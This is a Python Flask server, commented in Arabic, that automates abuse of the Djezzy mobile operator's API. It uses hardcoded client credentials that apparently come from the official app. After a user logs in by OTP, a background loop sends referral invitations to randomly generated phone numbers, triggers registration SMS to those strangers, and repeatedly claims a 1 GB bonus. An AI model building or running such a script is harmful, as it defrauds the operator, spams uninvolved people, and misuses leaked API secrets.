from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
import requests
import random
import time
import threading
from datetime import datetime
import os

app = Flask(__name__, static_folder='.', static_url_path='')
CORS(app)

# =============== تكوين API ديزي ===============
CLIENT_ID = "87pIExRhxBb3_wGsA5eSEfyATloa"
CLIENT_SECRET = "uf82p68Bgisp8Yg1Uz8Pf6_v1XYa"
BASE_URL = "https://apim.djezzy.dz/mobile-api"

HEADERS = {
    'User-Agent': "MobileApp/3.0.0",
    'Accept': "application/json",
    'Content-Type': "application/json",
    'accept-language': "fr"
}

# تخزين مؤقت للجلسات
user_sessions = {}

# =============== الصفحة الرئيسية ===============
@app.route('/')
def serve_index():
    """تقديم ملف الواجهة الرئيسي"""
    return send_from_directory('.', 'index.html')

# =============== طلب رمز التفعيل (OTP) ===============
@app.route('/api/send-otp', methods=['POST'])
def send_otp():
    """إرسال طلب OTP إلى الرقم"""
    try:
        data = request.json
        phone = data.get('phone', '')
        
        # تنسيق الرقم
        formatted_phone = format_phone(phone)
        if not formatted_phone:
            return jsonify({'success': False, 'message': 'رقم غير صحيح'}), 400
        
        print(f"📱 جاري إرسال OTP إلى: {formatted_phone}")
        
        # طلب OTP من API ديزي
        url = f"{BASE_URL}/oauth2/registration"
        params = {
            'msisdn': formatted_phone,
            'client_id': CLIENT_ID,
            'scope': 'smsotp'
        }
        
        payload = {
            "consent-agreement": [{"marketing-notifications": False}],
            "is-consent": True
        }
        
        response = requests.post(
            url, 
            params=params, 
            json=payload, 
            headers=HEADERS,
            timeout=15
        )
        
        print(f"📨 استجابة API: {response.status_code}")
        
        if response.status_code == 200:
            return jsonify({
                'success': True, 
                'message': 'تم إرسال الرمز',
                'phone': formatted_phone
            })
        else:
            return jsonify({
                'success': False, 
                'message': 'فشل في إرسال الرمز'
            }), 400
            
    except Exception as e:
        print(f"❌ خطأ: {e}")
        return jsonify({'success': False, 'message': str(e)}), 500

# =============== التحقق من الرمز والحصول على التوكن ===============
@app.route('/api/verify-otp', methods=['POST'])
def verify_otp():
    """التحقق من رمز OTP والحصول على التوكن"""
    try:
        data = request.json
        otp = data.get('otp')
        phone = data.get('phone')
        
        print(f"🔑 جاري التحقق من الرمز {otp} للرقم {phone}")
        
        # طلب التوكن من API ديزي
        url = f"{BASE_URL}/oauth2/token"
        payload = {
            'otp': otp,
            'mobileNumber': phone,
            'scope': 'djezzyAppV2',
            'client_id': CLIENT_ID,
            'client_secret': CLIENT_SECRET,
            'grant_type': 'mobile'
        }
        
        headers = HEADERS.copy()
        headers['Content-Type'] = 'application/x-www-form-urlencoded'
        
        response = requests.post(url, data=payload, headers=headers, timeout=15)
        
        if response.status_code == 200:
            token_data = response.json()
            return jsonify({
                'success': True,
                'token': token_data.get('access_token')
            })
        else:
            return jsonify({'success': False, 'message': 'الرمز غير صحيح'}), 400
            
    except Exception as e:
        return jsonify({'success': False, 'message': str(e)}), 500

# =============== بدء عملية التفعيل ===============
@app.route('/api/start-activation', methods=['POST'])
def start_activation():
    """بدء تفعيل المكافأة بشكل لا نهائي"""
    try:
        data = request.json
        phone = data.get('phone')
        token = data.get('token')
        
        # بدء التفعيل في خلفية منفصلة
        thread = threading.Thread(
            target=run_activation,
            args=(phone, token)
        )
        thread.daemon = True
        thread.start()
        
        return jsonify({'success': True})
        
    except Exception as e:
        return jsonify({'success': False, 'message': str(e)}), 500

def run_activation(phone, token):
    """دالة التفعيل الفعلية (30 محاولة)"""
    headers = HEADERS.copy()
    headers['Authorization'] = f"Bearer {token}"
    success_count = 0
    
    for i in range(30):
        try:
            # إنشاء رقم عشوائي
            target = "2137" + "".join([str(random.randint(0, 9)) for _ in range(8)])
            
            print(f"🔄 محاولة {i+1}: إرسال دعوة إلى {target}")
            
            # إرسال الدعوة
            inv = requests.post(
                f"{BASE_URL}/api/v1/services/mgm/send-invitation/{phone}",
                headers=headers,
                json={"msisdnReciever": target},
                timeout=10
            )
            
            if inv.status_code == 201:
                # تسجيل الرقم
                requests.post(
                    f"{BASE_URL}/oauth2/registration",
                    params={'msisdn': target, 'client_id': CLIENT_ID, 'scope': "smsotp"},
                    json={"consent-agreement": [{"marketing-notifications": False}], "is-consent": True},
                    headers=HEADERS,
                    timeout=10
                )
                
                time.sleep(1.5)
                
                # تفعيل المكافأة
                act = requests.post(
                    f"{BASE_URL}/api/v1/services/mgm/activate-reward/{phone}",
                    headers=headers,
                    json={"packageCode": "MGMBONUS1Go"},
                    timeout=10
                )
                
                if "successfully" in act.text.lower() or act.status_code == 200:
                    success_count += 1
                    print(f"✅ تم التفعيل! الإجمالي: {success_count}")
                    
        except Exception as e:
            print(f"❌ خطأ في المحاولة {i+1}: {e}")
            
        time.sleep(1)
    
    print(f"🏁 انتهت عملية التفعيل. تم التفعيل {success_count} مرة")

def format_phone(phone):
    """تنسيق رقم الهاتف"""
    phone = phone.replace(" ", "").replace("-", "").replace("+", "")
    if phone.startswith("0"):
        return "213" + phone[1:]
    elif phone.startswith("213"):
        return phone
    elif phone.startswith("5") or phone.startswith("6") or phone.startswith("7"):
        return "213" + phone
    return None

@app.route('/api/status')
def status():
    """فحص حالة الخادم"""
    return jsonify({
        'status': 'running',
        'time': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    })

if __name__ == "__main__":
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)